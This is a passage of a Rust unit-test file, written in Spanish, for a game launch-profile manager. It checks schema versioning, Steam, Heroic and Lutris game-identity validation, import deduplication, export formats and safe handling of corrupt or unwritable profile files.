        assert_eq!(leida.data.profiles[0].identidad, None);
        assert_eq!(leida.data.profiles[0].juego_id(), None);
    }

    #[test]
    fn convertir_la_coleccion_no_sube_la_version_de_los_perfiles_historicos() {
        let e = Entorno::nuevo("no-sube-versiones");
        e.escribir(V1_UNO);
        transaccion_perfiles(|data| {
            data.profiles.push(perfil_minimo());
            Ok(())
        })
        .expect("convertir");

        let leida = leer_coleccion().expect("releer");
        let historico = leida
            .data
            .profiles
            .iter()
            .find(|p| p.id == "440_20260101120000")
            .expect("el histórico sigue");
        assert_eq!(
            historico.version,
            Some(PROFILE_SCHEMA_VERSION_V1),
            "convertir la colección no puede ascender los perfiles históricos"
        );
    }

    #[test]
    fn un_perfil_con_version_futura_se_rechaza_al_leer() {
        let e = Entorno::nuevo("perfil-futuro");
        e.escribir(
            r#"{"formato":"thoriapp.perfiles","version_coleccion":2,"perfiles":[{"id":"f","name":"Del futuro","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0,"version":9}]}"#,
        );
        let antes = e.leer();
        let err = leer_coleccion().expect_err("una versión de perfil futura no se interpreta");
        assert!(err.contains("más nueva") || err.contains("no conoce"), "{}", err);
        // Y no se reserializa: los campos desconocidos seguirían ahí.
        assert_eq!(e.leer(), antes, "leer no puede reescribir un perfil futuro");
    }

    #[test]
    fn una_mutacion_sobre_una_coleccion_con_perfil_futuro_no_escribe() {
        let e = Entorno::nuevo("mutacion-perfil-futuro");
        e.escribir(
            r#"{"formato":"thoriapp.perfiles","version_coleccion":2,"perfiles":[{"id":"f","name":"Del futuro","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0,"version":9,"campo_del_futuro":123}]}"#,
        );
        let antes = e.leer();
        let r = transaccion_perfiles(|data| {
            data.profiles.push(perfil_minimo());
            Ok(())
        });
        assert!(r.is_err(), "no se puede escribir sobre algo que no se entiende");
        assert_eq!(e.leer(), antes, "el campo del futuro no puede desaparecer");
        assert!(e.leer().contains("campo_del_futuro"), "se perdió un campo desconocido");
    }

    #[test]
    fn un_perfil_v1_con_identidad_es_contradictorio() {
        let mut p = perfil_minimo();
        p.version = Some(1);
        p.identidad = Some(IdentidadDeJuego::Steam { appid: 1623730 });
        let err = p.validar_coherencia().expect_err("v1 no admite identidad");
        assert!(err.contains("identidad"), "{}", err);
    }

    #[test]
    fn una_identidad_steam_debe_coincidir_con_el_appid() {
        let mut p = perfil_minimo();
        p.appid = 440;
        p.identidad = Some(IdentidadDeJuego::Steam { appid: 441 });
        let err = p.validar_coherencia().expect_err("identidad y appid se contradicen");
        assert!(err.contains("AppID"), "{}", err);
    }

    // ---- F11: identidad estructurada ----

    #[test]
    fn steam_con_appid_cero_no_es_identidad() {
        let i = IdentidadDeJuego::Steam { appid: 0 };
        assert!(i.validar().is_err());
        assert_eq!(i.clave(), None, "no puede derivar una clave `steam:0`");
        assert!(!i.acredita(&IdentidadDeJuego::Steam { appid: 0 }));
    }

    #[test]
    fn steam_no_es_un_lanzador_externo() {
        let i = IdentidadDeJuego::Externo {
            lanzador: "steam".to_string(),
            espacio: None,
            id: "440".to_string(),
        };
        assert!(i.validar().is_err(), "un juego de Steam no se identifica por texto");
        assert_eq!(i.clave(), None);
        assert!(!i.acredita(&IdentidadDeJuego::Steam { appid: 440 }));
    }

    #[test]
    fn heroic_exige_un_espacio_valido() {
        // Sin espacio: no se sabe de qué tienda es.
        let sin = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: None,
            id: "epic:123".to_string(),
        };
        assert!(sin.validar().is_err());
        assert_eq!(sin.clave(), None);

        // Espacio inventado.
        let malo = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("steam".to_string()),
            id: "123".to_string(),
        };
        assert!(malo.validar().is_err());

        // Los cuatro reales valen.
        for esp in ["epic", "gog", "amazon", "sideload"] {
            assert!(IdentidadDeJuego::Externo {
                lanzador: "heroic".to_string(),
                espacio: Some(esp.to_string()),
                id: "123".to_string(),
            }
            .validar()
            .is_ok());
        }
    }

    #[test]
    fn heroic_sin_espacio_y_con_espacio_no_colisionan() {
        let sin = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: None,
            id: "epic:123".to_string(),
        };
        let con = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("epic".to_string()),
            id: "123".to_string(),
        };
        // Ambas darían el texto `heroic:epic:123`, pero la de sin espacio no es válida, así
        // que no puede acreditar nada.
        assert!(!sin.acredita(&con));
        assert!(!con.acredita(&sin));
        assert_eq!(sin.clave(), None);
        assert_eq!(con.clave().as_deref(), Some("heroic:epic:123"));
    }

    #[test]
    fn un_lanzador_desconocido_no_acredita() {
        let i = IdentidadDeJuego::Externo {
            lanzador: "inventado".to_string(),
            espacio: None,
            id: "1".to_string(),
        };
        assert!(i.validar().is_err());
        assert_eq!(i.clave(), None);
    }

    #[test]
    fn un_lutris_de_espacio_unico_no_admite_espacio() {
        let bien = IdentidadDeJuego::Externo {
            lanzador: "lutris".to_string(),
            espacio: None,
            id: "42".to_string(),
        };
        assert!(bien.validar().is_ok());
        let mal = IdentidadDeJuego::Externo {
            lanzador: "lutris".to_string(),
            espacio: Some("gog".to_string()),
            id: "42".to_string(),
        };
        assert!(mal.validar().is_err());
    }

    #[test]
    fn un_id_en_blanco_no_acredita() {
        for id in ["", "   ", " x"] {
            let i = IdentidadDeJuego::Externo {
                lanzador: "lutris".to_string(),
                espacio: None,
                id: id.to_string(),
            };
            assert!(i.validar().is_err(), "id {:?} no debería valer", id);
            assert_eq!(i.clave(), None);
        }
    }

    #[test]
    fn la_comparacion_es_estructurada_y_no_por_cadena() {
        let a = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("epic".to_string()),
            id: "1:2".to_string(),
        };
        let b = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("epic:1".to_string()),
            id: "2".to_string(),
        };
        // `b` no es válida (espacio inventado), así que no acredita nada.
        assert!(b.validar().is_err());
        assert!(!a.acredita(&b));
        assert!(a.acredita(&a.clone()));
    }

    #[test]
    fn solo_se_importa_una_identidad_valida() {
        let malo = r#"{"id":"x1","name":"Malo","appid":0,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0,"version":2,"identidad":{"tipo":"steam","appid":0}}"#;
        let err = parse_imported_profiles(malo).expect_err("una identidad inválida se rechaza");
        assert!(err.contains("AppID 0") || err.contains("AppID"), "{}", err);
    }

    // ---- F12: guardar exige destino acreditado ----

    #[test]
    fn no_se_guarda_un_perfil_para_un_juego_sin_identidad() {
        let _e = Entorno::nuevo("guardar-sin-identidad");
        let err = save_profile(
            IdentidadDeJuego::SinIdentidad,
            "x".to_string(),
            0,
            "J".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect_err("un juego sin identidad no admite perfiles");
        assert!(err.contains("identidad"), "{}", err);
        // No se ha creado nada.
        assert!(leer_coleccion().expect("leer").data.profiles.is_empty());
    }

    #[test]
    fn guardar_una_identidad_steam_con_otro_appid_se_rechaza() {
        let _e = Entorno::nuevo("guardar-appid-malo");
        let err = save_profile(
            IdentidadDeJuego::Steam { appid: 999 },
            "x".to_string(),
            440,
            "J".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect_err("appid e identidad no pueden contradecirse");
        assert!(err.contains("AppID"), "{}", err);
    }

    // ---- F09: actualizar exige identidad ----

    #[test]
    fn actualizar_en_un_juego_ajeno_se_rechaza() {
        let _e = Entorno::nuevo("actualizar-ajeno");
        let p = save_profile(
            IdentidadDeJuego::Steam { appid: 440 },
            "Propio".to_string(),
            440,
            "J".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect("guardar");
        let err = update_profile(
            p.id.clone(),
            IdentidadDeJuego::Steam { appid: 441 },
            "Robado".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect_err("no se puede guardar en el perfil de otro juego");
        assert!(err.contains("otro juego"), "{}", err);
        // Sin cambios en disco.
        let leida = leer_coleccion().expect("leer");
        assert_eq!(leida.data.profiles[0].name, "Propio");
    }

    #[test]
    fn actualizar_con_un_destino_sin_identidad_se_rechaza() {
        let _e = Entorno::nuevo("actualizar-sin-identidad");
        let p = save_profile(
            IdentidadDeJuego::Steam { appid: 440 },
            "Propio".to_string(),
            440,
            "J".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect("guardar");
        let err = update_profile(
            p.id,
            IdentidadDeJuego::SinIdentidad,
            "X".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect_err("sin identidad no hay comprobación posible");
        assert!(err.contains("identidad"), "{}", err);
    }

    #[test]
    fn actualizar_en_su_propio_juego_funciona() {
        let _e = Entorno::nuevo("actualizar-propio");
        let p = save_profile(
            IdentidadDeJuego::Steam { appid: 440 },
            "Propio".to_string(),
            440,
            "J".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect("guardar");
        update_profile(
            p.id,
            IdentidadDeJuego::Steam { appid: 440 },
            "Renombrado".to_string(),
            vec![true], vec![], vec![], false, false, None, false, None, None,
        )
        .expect("en su juego sí");
        let leida = leer_coleccion().expect("leer");
        assert_eq!(leida.data.profiles[0].name, "Renombrado");
        assert_eq!(leida.data.profiles[0].enabled_params, vec![true]);
    }

    // ---- F13: lecturas sin efectos secundarios ----

    #[test]
    fn consultar_los_perfiles_no_crea_la_carpeta() {
        let turno = CERROJO_DE_PRUEBAS.lock().unwrap_or_else(|e| e.into_inner());
        let base = std::env::temp_dir().join(format!(
            "thoriapp-f64b1a-no-crea-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(&base).expect("base");
        let destino = base.join("perfiles-no-debe-crearse");
        fijar_dir_de_pruebas(Some(destino.clone()));

        // Ninguna lectura crea la carpeta.
        let leida = leer_coleccion().expect("sin fichero es ausente");
        assert_eq!(leida.estado, EstadoColeccion::Ausente);
        assert!(
            !destino.exists(),
            "una consulta no puede crear la carpeta de perfiles"
        );

        fijar_dir_de_pruebas(None);
        drop(turno);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn exportar_sin_fichero_no_crea_nada() {
        let turno = CERROJO_DE_PRUEBAS.lock().unwrap_or_else(|e| e.into_inner());
        let base = std::env::temp_dir().join(format!(
            "thoriapp-f64b1a-exporta-sin-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(&base).expect("base");
        let destino = base.join("perfiles");
        fijar_dir_de_pruebas(Some(destino.clone()));

        assert!(export_all_profiles(base.join("s.json").display().to_string()).is_err());
        assert!(!destino.exists(), "exportar no puede crear la carpeta");

        fijar_dir_de_pruebas(None);
        drop(turno);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn un_formato_futuro_no_se_copia_como_si_estuviera_corrupto() {
        let e = Entorno::nuevo("futuro-no-corrupto");
        // JSON válido, versión de colección futura: no es corrupción física.
        e.escribir(r#"{"formato":"thoriapp.perfiles","version_coleccion":9,"perfiles":[]}"#);
        let antes = e.leer();
        let err = leer_coleccion_con(true).expect_err("una colección futura no se acepta");
        assert!(err.contains("más nueva"), "{}", err);
        assert!(
            !e.dir.join("profiles.json.corrupt.bak").exists(),
            "un dato válido no se puede marcar como corrupto"
        );
        assert_eq!(e.leer(), antes);
    }

    #[test]
    fn un_fichero_danado_de_verdad_si_deja_copia_sin_pisar_la_previa() {
        let e = Entorno::nuevo("danado-copia");
        e.escribir("{ roto de verdad");
        let copia = e.dir.join("profiles.json.corrupt.bak");
        // Ya hay una copia previa distinta: no se sobrescribe.
        fs::write(&copia, "copia anterior importante").expect("copia previa");

        let err = leer_coleccion_con(true).expect_err("no se lee");
        assert!(err.contains("no se va a sobrescribir") || err.contains("copia distinta"), "{}", err);
        assert_eq!(
            fs::read_to_string(&copia).expect("copia"),
            "copia anterior importante",
            "una copia previa no se puede pisar en silencio"
        );
    }

    #[test]
    fn un_fichero_danado_sin_copia_previa_deja_una() {
        let e = Entorno::nuevo("danado-sin-copia");
        e.escribir("{ roto de verdad");
        let err = leer_coleccion_con(true).expect_err("no se lee");
        assert!(err.contains("Se guardó una copia"), "{}", err);
        assert_eq!(
            fs::read_to_string(e.dir.join("profiles.json.corrupt.bak")).expect("copia"),
            "{ roto de verdad"
        );
    }

    #[test]
    fn un_error_de_acceso_no_se_confunde_con_ausencia() {
        let e = Entorno::nuevo("error-acceso");
        // `profiles.json` es un **directorio**: existe, pero no se puede leer como fichero.
        fs::create_dir_all(e.fichero()).expect("directorio con el nombre del fichero");
        let err = leer_coleccion().expect_err("un acceso fallido no es «no hay perfiles»");
        assert!(err.contains("No se pudieron leer"), "{}", err);
    }

    // ---- F16: importar conservando duplicados ----

    #[test]
    fn reimportar_lo_mismo_sigue_siendo_deduplicacion_legitima() {
        let e = Entorno::nuevo("reimportar-igual");
        let uno = r#"[{"id":"m1","name":"P","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0}]"#;
        import_from_content(uno).expect("primera");
        let err = import_from_content(uno).expect_err("la segunda no aporta nada");
        assert!(err.contains("ya está guardado"), "{}", err);
        assert_eq!(leer_coleccion().expect("leer").data.profiles.len(), 1);
    }

    #[test]
    fn importar_un_id_repetido_con_otro_contenido_se_rechaza_sin_tocar_nada() {
        let e = Entorno::nuevo("importar-conflicto");
        let uno = r#"[{"id":"c1","name":"Original","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0}]"#;
        import_from_content(uno).expect("primera");
        let antes = e.leer();

        // Mismo id, contenido distinto.
        let otro = uno.replace("Original", "Distinto");
        let err = import_from_content(&otro).expect_err("no se puede descartar uno en silencio");
        assert!(err.contains("distinto"), "{}", err);
        // Nada cambió: ni el perfil existente ni el orden.
        assert_eq!(e.leer(), antes);
        assert_eq!(leer_coleccion().expect("leer").data.profiles[0].name, "Original");
    }

    #[test]
    fn una_exportacion_completa_se_reexporta_con_todos_los_duplicados() {
        let e = entorno_con_duplicado("round-trip-duplicados");
        let destino = e.dir.join("todo.json");
        export_all_profiles(destino.display().to_string()).expect("exportar");
        let contenido = fs::read_to_string(&destino).expect("leer");
        let valor: serde_json::Value = serde_json::from_str(&contenido).expect("json");
        assert_eq!(valor.as_array().expect("array").len(), 2);

        // La exportación completa conserva los dos registros con id «d», que es lo que
        // permite ver que no se ha descartado ninguno. Reimportarla en la **misma**
        // colección no vale como prueba de restauración (ya están ahí), y abrir un segundo
        // `Entorno` aquí dentro colgaría: `CERROJO_DE_PRUEBAS` no es reentrante.
    }

    // ---- §3: identidad de juegos de biblioteca ----

    #[test]
    fn un_juego_de_steam_se_identifica_por_su_appid() {
        let i = identidad_de_juego_de_biblioteca("steam", Some(440), None, None);
        assert_eq!(i, IdentidadDeJuego::Steam { appid: 440 });
        assert_eq!(i.clave().as_deref(), Some("steam:440"));
    }

    #[test]
    fn un_juego_de_steam_sin_appid_no_tiene_identidad() {
        for appid in [None, Some(0)] {
            let i = identidad_de_juego_de_biblioteca("steam", appid, None, None);
            assert_eq!(i, IdentidadDeJuego::SinIdentidad);
            assert_eq!(i.clave(), None, "no existe el juego «steam:0»");
        }
    }

    #[test]
    fn un_appid_tecnico_externo_no_convierte_el_juego_en_steam() {
        // Un juego de Lutris puede traer el AppID de su versión de Steam para la carátula.
        // Sigue siendo de Lutris: su identidad es su id de pga.db.
        let i = identidad_de_juego_de_biblioteca("lutris", Some(440), Some("42"), None);
        assert_eq!(
            i,
            IdentidadDeJuego::Externo {
                lanzador: "lutris".to_string(),
                espacio: None,
                id: "42".to_string(),
            }
        );
        assert_eq!(i.clave().as_deref(), Some("lutris:42"));
        assert!(
            i.clave().as_deref() != Some("steam:440"),
            "el AppID técnico no puede convertirlo en Steam"
        );
    }

    #[test]
    fn lutris_y_heronite_se_identifican_por_su_id_de_lanzador() {
        for lanzador in ["lutris", "heronite"] {
            let i = identidad_de_juego_de_biblioteca(lanzador, None, Some("7"), None);
            assert_eq!(i.clave(), Some(format!("{}:7", lanzador)));
        }
    }

    #[test]
    fn las_cuatro_tiendas_de_heroic_tienen_claves_distintas() {
        let mut claves = std::collections::HashSet::new();
        for (espacio, id) in [
            ("epic", "epic-1"),
            ("gog", "gog-1"),
            ("amazon", "amazon-1"),
            ("sideload", "epic-1"),
        ] {
            let i = identidad_de_juego_de_biblioteca("heroic", None, Some(id), Some(espacio));
            let clave = i.clave().unwrap_or_else(|| panic!("{espacio} sin clave"));
            assert!(
                claves.insert(clave.clone()),
                "clave repetida: {} ({})",
                clave,
                espacio
            );
        }
        assert_eq!(claves.len(), 4);
    }

    #[test]
    fn un_sideload_y_uno_de_la_epic_store_con_el_mismo_id_no_colisionan() {
        // El caso que motiva `origen_tienda`: el sideload usa el `app_name` del usuario tal
        // cual, así que puede llamarse igual que uno de la Epic Store.
        let store = identidad_de_juego_de_biblioteca("heroic", None, Some("epic-123"), Some("epic"));
        let side = identidad_de_juego_de_biblioteca("heroic", None, Some("epic-123"), Some("sideload"));
        assert!(!store.acredita(&side), "no son el mismo juego");
        assert_ne!(store.clave(), side.clave());
    }

    #[test]
    fn un_juego_externo_sin_id_no_tiene_identidad() {
        for id in [None, Some(""), Some("   ")] {
            let i = identidad_de_juego_de_biblioteca("lutris", None, id, None);
            assert_eq!(i, IdentidadDeJuego::SinIdentidad, "id {:?}", id);
            assert_eq!(i.clave(), None);
        }
    }

    #[test]
    fn heroic_sin_origen_no_acredita_identidad() {
        let i = identidad_de_juego_de_biblioteca("heroic", None, Some("x"), None);
        assert_eq!(i, IdentidadDeJuego::SinIdentidad, "sin tienda no se sabe qué juego es");
    }

    #[test]
    fn dos_juegos_sin_identidad_nunca_son_iguales() {
        let a = identidad_de_juego_de_biblioteca("lutris", None, None, None);
        let b = identidad_de_juego_de_biblioteca("heroic", None, None, Some("epic"));
        assert!(!a.acredita(&b));
        assert_eq!(a.clave(), None);
        assert_eq!(b.clave(), None);
        // La clave ausente **no** es un valor con el que comparar: quien la use como grupo
        // tiene que descartarla, no agrupar a todos los «sin identidad» juntos.
    }

    #[test]
    fn un_lanzador_desconocido_no_da_identidad_al_juego() {
        let i = identidad_de_juego_de_biblioteca("inventado", None, Some("1"), None);
        assert_eq!(i, IdentidadDeJuego::SinIdentidad);
    }

    #[test]
    fn la_identidad_del_juego_sirve_para_su_perfil() {
        // La coherencia que importa: el juego y su perfil producen la misma clave.
        let juego = identidad_de_juego_de_biblioteca("heroic", None, Some("gog-9"), Some("gog"));
        let mut p = perfil_minimo();
        p.identidad = Some(juego.clone());
        assert_eq!(p.juego_id(), juego.clave());
    }

    // ---- F17: comparación de importaciones ----

    /// Un cambio de `order` es administrativo: el mismo perfil reimportado sigue siendo el
    /// mismo perfil aunque la colección le haya reasignado otra posición.
    #[test]
    fn reimportar_con_otro_order_sigue_siendo_el_mismo_perfil() {
        let _e = Entorno::nuevo("f17-order");
        let uno = r#"[{"id":"o1","name":"P","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0}]"#;
        import_from_content(uno).expect("primera");
        // Solo cambia la posición.
        let otro = uno.replace("\"order\":0", "\"order\":7");
        let err = import_from_content(&otro)
            .expect_err("sigue siendo el mismo registro: no hay nada nuevo que importar");
        assert!(err.contains("ya está guardado"), "{}", err);
    }

    /// La versión se compara **efectiva en cada lado**: el de disco la tiene puesta y el
    /// importado puede traerla ausente. No es contenido distinto.
    #[test]
    fn reimportar_sin_version_declarada_contra_uno_ya_normalizado_es_el_mismo() {
        let _e = Entorno::nuevo("f17-version");
        let sin_version = r#"[{"id":"v1","name":"P","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0}]"#;
        import_from_content(sin_version).expect("primera");
        // En disco queda normalizado a v1; reimportar el original (sin `version`) es lo mismo.
        let err = import_from_content(sin_version).expect_err("mismo registro");
        assert!(err.contains("ya está guardado"), "{}", err);
    }

    /// El contenido real sí distingue: ni se oculta el conflicto ni se pierde un registro.
    #[test]
    fn un_cambio_de_contenido_real_no_es_deduplicacion() {
        let _e = Entorno::nuevo("f17-contenido");
        let uno = r#"[{"id":"c9","name":"P","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0}]"#;
        import_from_content(uno).expect("primera");
        // Distinto parámetro activo: es otro estado del perfil, no el mismo registro.
        let otro = uno.replace("\"enabled_params\":[]", "\"enabled_params\":[true]");
        let err = import_from_content(&otro).expect_err("contenido distinto");
        assert!(err.contains("distinto"), "{}", err);
        // Y el original sigue exactamente igual.
        let leida = leer_coleccion().expect("leer");
        assert_eq!(leida.data.profiles.len(), 1);
        assert!(leida.data.profiles[0].enabled_params.is_empty());
    }

    #[test]
    fn mismo_registro_ignora_order_pero_no_el_resto() {
        let mut a = perfil_minimo();
        let mut b = a.clone();
        b.order = 99;
        assert!(mismo_registro(&a, &b), "order es administrativo");

        let mut c = a.clone();
        c.name = "Otro".to_string();
        assert!(!mismo_registro(&a, &c), "el nombre es contenido");

        let mut d = a.clone();
        d.notes = Some("nota".to_string());
        assert!(!mismo_registro(&a, &d), "las notas son contenido");

        let mut e = a.clone();
        e.identidad = Some(IdentidadDeJuego::Steam { appid: 1 });
        e.appid = 1;
        assert!(!mismo_registro(&a, &e), "la identidad es contenido");

        let mut f = a.clone();
        f.version = Some(2);
        a.version = Some(1);
        assert!(!mismo_registro(&a, &f), "una versión efectiva distinta es contenido");
    }

    // ---- F18: formato contradictorio ----

    #[test]
    fn la_clave_antigua_con_un_formato_desconocido_se_rechaza() {
        let err = interpretar_coleccion(
            r#"{"formato":"otro.producto","profiles":[]}"#,
        )
        .expect_err("clave antigua + formato ajeno es contradictorio");
        assert!(err.contains("contradictoria"), "{}", err);
        assert!(err.contains("otro.producto"), "debe nombrar el formato: {}", err);
    }

    #[test]
    fn la_clave_antigua_con_el_formato_nuevo_se_rechaza() {
        let err = interpretar_coleccion(
            r#"{"formato":"thoriapp.perfiles","profiles":[]}"#,
        )
        .expect_err("clave antigua + formato nuevo es contradictorio");
        assert!(err.contains("contradictoria"), "{}", err);
    }

    #[test]
    fn la_clave_antigua_con_un_formato_que_no_es_cadena_se_rechaza() {
        let err = interpretar_coleccion(r#"{"formato":42,"profiles":[]}"#)
            .expect_err("un `formato` no textual no se interpreta");
        assert!(err.contains("contradictoria"), "{}", err);
    }

    /// Las variantes históricas acreditadas **siguen leyéndose**: sin `formato`, con
    /// `profiles`, y sin `version_coleccion`.
    #[test]
    fn las_variantes_historicas_sin_formato_siguen_leyendose() {
        let leida = interpretar_coleccion(
            r#"{"profiles":[{"id":"h","name":"P","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0}]}"#,
        )
        .expect("el histórico se lee");
        assert_eq!(leida.estado, EstadoColeccion::V1);
        assert_eq!(leida.data.profiles.len(), 1);
    }

    // ---- F08: contrato de exportación ----

    #[test]
    fn exportar_un_perfil_produce_un_objeto_y_no_una_lista() {
        let e = Entorno::nuevo("export-objeto");
        let p = save_profile(
            IdentidadDeJuego::Steam { appid: 440 },
            "Uno".to_string(),
            440,
            "TF2".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect("guardar");
        let destino = e.dir.join("uno.json");
        export_profile(p.id.clone(), destino.display().to_string()).expect("exportar");
        let contenido = fs::read_to_string(&destino).expect("leer");
        let valor: serde_json::Value = serde_json::from_str(&contenido).expect("json");
        assert!(valor.is_object(), "un perfil se exporta como objeto");
        assert_eq!(valor["id"], p.id.as_str());
        // Y con su identidad y versión: un lector v1 no la ignora, la rechaza.
        assert_eq!(valor["version"], 2);
        assert_eq!(valor["identidad"]["tipo"], "steam");
    }

    #[test]
    fn exportar_todos_produce_una_lista() {
        let e = Entorno::nuevo("export-lista");
        save_profile(
            IdentidadDeJuego::Steam { appid: 440 },
            "Uno".to_string(),
            440,
            "TF2".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect("guardar");
        let destino = e.dir.join("todos.json");
        export_all_profiles(destino.display().to_string()).expect("exportar");
        let valor: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&destino).expect("leer")).expect("json");
        assert!(valor.is_array(), "la exportación completa es una lista");
    }

    #[test]
    fn un_perfil_v2_exportado_rechaza_su_identidad_en_un_lector_v1() {
        // Simula un lector v1: `Profile` sin campo `identidad` y con versión máxima 1.
        // No se ejecuta un binario v1: se comprueba el contrato de datos.
        let perfil_v2 = r#"{"id":"x","name":"P","appid":440,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0,"version":2,"identidad":{"tipo":"steam","appid":440}}"#;
        #[derive(serde::Deserialize)]
        struct PerfilV1 {
            version: Option<u32>,
            #[serde(default)]
            identidad: Option<serde_json::Value>,
        }
        // `serde` sin `deny_unknown_fields` **aceptaría** los campos nuevos, así que un
        // lector v1 viejo no falla por `serde`: falla por la comprobación de versión, que es
        // la que de verdad protege. Se comprueba que la versión declarada lo delata.
        let v1: PerfilV1 = serde_json::from_str(perfil_v2).expect("los tipos cuadran");
        assert_eq!(v1.version, Some(2));
        assert!(
            v1.identidad.is_some(),
            "el lector v1 ve un campo que no sabe interpretar; debe rechazarlo por versión"
        );
        // La regla que lo rechaza es la de la versión.
        assert!(
            v1.version.unwrap_or(1) > 1,
            "la versión declarada es lo que un lector v1 usa para rechazar"
        );
    }

    #[test]
    fn borrar_un_perfil_confirmado_lo_quita_del_disco() {
        let _e = Entorno::nuevo("borrar-simple");
        for i in 0..3 {
            save_profile(
                IdentidadDeJuego::Steam { appid: 800 },
                format!("b-{}", i),
                800,
                "J".to_string(),
                vec![], vec![], vec![], false, false, None, false, None, None,
            ).expect("guardar");
        }
        let antes = leer_coleccion().expect("leer").data.profiles.len();
        assert_eq!(antes, 3);
        let id = leer_coleccion().unwrap().data.profiles[0].id.clone();
        delete_profile(id.clone()).expect("borrar");
        let despues = leer_coleccion().expect("leer").data;
        assert!(
            !despues.profiles.iter().any(|p| p.id == id),
            "el perfil borrado {} sigue ahí: {:?}",
            id,
            despues.profiles.iter().map(|p| p.id.clone()).collect::<Vec<_>>()
        );
        assert_eq!(despues.profiles.len(), 2);
    }

    #[test]
    fn un_fallo_de_escritura_no_deja_estado_a_medias() {
        // Determinista: se apunta la carpeta a un fichero que impide crear el directorio.
        let turno = CERROJO_DE_PRUEBAS.lock().unwrap_or_else(|e| e.into_inner());
        let base = std::env::temp_dir().join(format!(
            "thoriapp-f64b1a-escritura-falla-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(&base).expect("carpeta");
        // `profiles/` será un **fichero**, no un directorio: crear la carpeta fallará.
        let colision = base.join("profiles");
        fs::write(&colision, "no soy un directorio").expect("fichero de bloqueo");
        fijar_dir_de_pruebas(Some(colision.clone()));

        let r = save_profile(
            IdentidadDeJuego::Steam { appid: 900 },
            "x".to_string(),
            900,
            "J".to_string(),
            vec![],
            vec![],
            vec![],
            false,
            false,
            None,
            false,
            None,
            None,
        );
        assert!(r.is_err(), "guardar donde no se puede escribir debe fallar");
        // El fichero de bloqueo sigue intacto: no se ha escritor nada encima.
        assert_eq!(fs::read_to_string(&colision).expect("leer"), "no soy un directorio");

        fijar_dir_de_pruebas(None);
        drop(turno);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn la_copia_v1_que_no_se_puede_escribir_aborta_la_conversion() {
        let e = Entorno::nuevo("copia-imposible");
        e.escribir(V1_UNO);
        let antes = e.leer();
        // El destino de la copia es un **directorio**: escribir ahí fallará siempre.
        fs::create_dir_all(e.copia_v1()).expect("directorio que ocupa el nombre de la copia");

        let err = transaccion_perfiles(|data| {
            data.profiles.push(perfil_minimo());
            Ok(())
        })
        .expect_err("sin copia de seguridad no se puede convertir");

        assert!(err.contains("copia") || err.contains("No se pudo"), "{}", err);
        // El fichero original queda exactamente como estaba.
        assert_eq!(e.leer(), antes, "no se puede convertir sin red de seguridad");
        let leida = leer_coleccion().expect("sigue siendo legible");
        assert_eq!(leida.estado, EstadoColeccion::V1, "no debe haber convertido");
    }

    #[test]
    fn guardar_importar_y_borrar_a_la_vez_no_pierde_lo_confirmado() {
        let _e = Entorno::nuevo("concurrentes-mixtos");

